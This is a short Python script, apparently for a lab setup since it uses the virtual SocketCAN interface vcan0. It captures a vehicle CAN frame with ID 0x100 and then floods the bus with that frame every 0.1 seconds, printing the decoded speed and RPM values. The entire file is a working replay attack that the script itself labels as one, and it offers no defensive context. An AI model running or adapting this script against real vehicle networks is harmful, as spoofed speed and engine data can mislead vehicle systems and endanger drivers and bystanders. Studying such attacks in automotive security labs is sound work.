import can
import time

bus = can.interface.Bus(
    channel='vcan0',
    interface='socketcan'
)

captured_msg = None

print("Waiting to capture a legitimate frame...")

while captured_msg is None:
    msg = bus.recv()

    if msg.arbitration_id == 0x100:
        captured_msg = msg
        print("Captured frame:")
        print(captured_msg)

print("\nStarting replay attack...\n")

while True:
    bus.send(captured_msg)

    speed = captured_msg.data[0]
    rpm = captured_msg.data[1] | (captured_msg.data[2] << 8)

    print(f"Replaying Speed={speed} RPM={rpm}")

    time.sleep(0.1)